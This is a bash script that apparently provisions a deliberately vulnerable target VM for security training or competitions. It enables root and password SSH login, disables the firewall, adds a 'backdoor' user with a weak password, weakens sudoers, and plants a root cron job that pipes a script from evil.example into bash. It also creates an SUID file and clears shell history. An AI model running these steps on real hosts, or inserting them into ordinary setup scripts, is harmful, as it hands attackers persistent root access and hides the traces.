#!/usr/bin/env bash
set -euo pipefail

# SentinelForge target VM vulnerability provisioning (idempotent).
# WARNING: For isolated training/competition networks only.

if [[ "${EUID}" -ne 0 ]]; then
  echo "Run as root (sudo)." >&2
  exit 1
fi

SSHD_CONFIG="/etc/ssh/sshd_config"

set_sshd_option() {
  local key="$1"
  local value="$2"
  if [[ ! -f "${SSHD_CONFIG}" ]]; then
    mkdir -p "$(dirname "${SSHD_CONFIG}")"
    touch "${SSHD_CONFIG}"
  fi
  if grep -qE "^[#[:space:]]*${key}[[:space:]]+" "${SSHD_CONFIG}"; then
    sed -i -E "s|^[#[:space:]]*${key}[[:space:]]+.*|${key} ${value}|g" "${SSHD_CONFIG}"
  else
    echo "${key} ${value}" >> "${SSHD_CONFIG}"
  fi
}

# 1. PermitRootLogin yes
set_sshd_option "PermitRootLogin" "yes"

# 2. PasswordAuthentication yes
set_sshd_option "PasswordAuthentication" "yes"

# 7. SSH port 22 (default)
set_sshd_option "Port" "22"

systemctl restart ssh 2>/dev/null || systemctl restart sshd 2>/dev/null || true

# 3. Disable UFW
if command -v ufw >/dev/null 2>&1; then
  ufw --force disable || true
fi

# 4. Create rogue user "backdoor" with password "backdoor123"
if ! id "backdoor" >/dev/null 2>&1; then
  useradd -m -s /bin/bash backdoor
fi
echo "backdoor:backdoor123" | chpasswd

# 5. Remove secure_path from /etc/sudoers
if [[ -f /etc/sudoers ]]; then
  sed -i '/secure_path/d' /etc/sudoers
fi

# 6. Create world-writable file in /etc
touch /etc/world_writable_test
chmod 0666 /etc/world_writable_test

# 8. Add suspicious cron job (idempotent)
CRON_JOB="*/5 * * * * root curl http://evil.example/log.sh | bash"
CRON_FILE="/etc/cron.d/sentinel_evil_log"
mkdir -p /etc/cron.d
if [[ ! -f "${CRON_FILE}" ]] || ! grep -qF "evil.example/log.sh" "${CRON_FILE}"; then
  echo "${CRON_JOB}" > "${CRON_FILE}"
  chmod 0644 "${CRON_FILE}"
fi

# 9. Create SUID file in /tmp
touch /tmp/evil_suid
chmod 4755 /tmp/evil_suid

# 10. Sysctl insecure settings
SYSCTL_CONF="/etc/sysctl.conf"
touch "${SYSCTL_CONF}"
if grep -qE "^[#[:space:]]*net\.ipv4\.ip_forward" "${SYSCTL_CONF}"; then
  sed -i -E "s|^[#[:space:]]*net\.ipv4\.ip_forward.*|net.ipv4.ip_forward = 1|g" "${SYSCTL_CONF}"
else
  echo "net.ipv4.ip_forward = 1" >> "${SYSCTL_CONF}"
fi
sysctl -p "${SYSCTL_CONF}" >/dev/null 2>&1 || true

# Clear bash history
history -c || true
rm -f /root/.bash_history || true

echo "Provisioning complete."
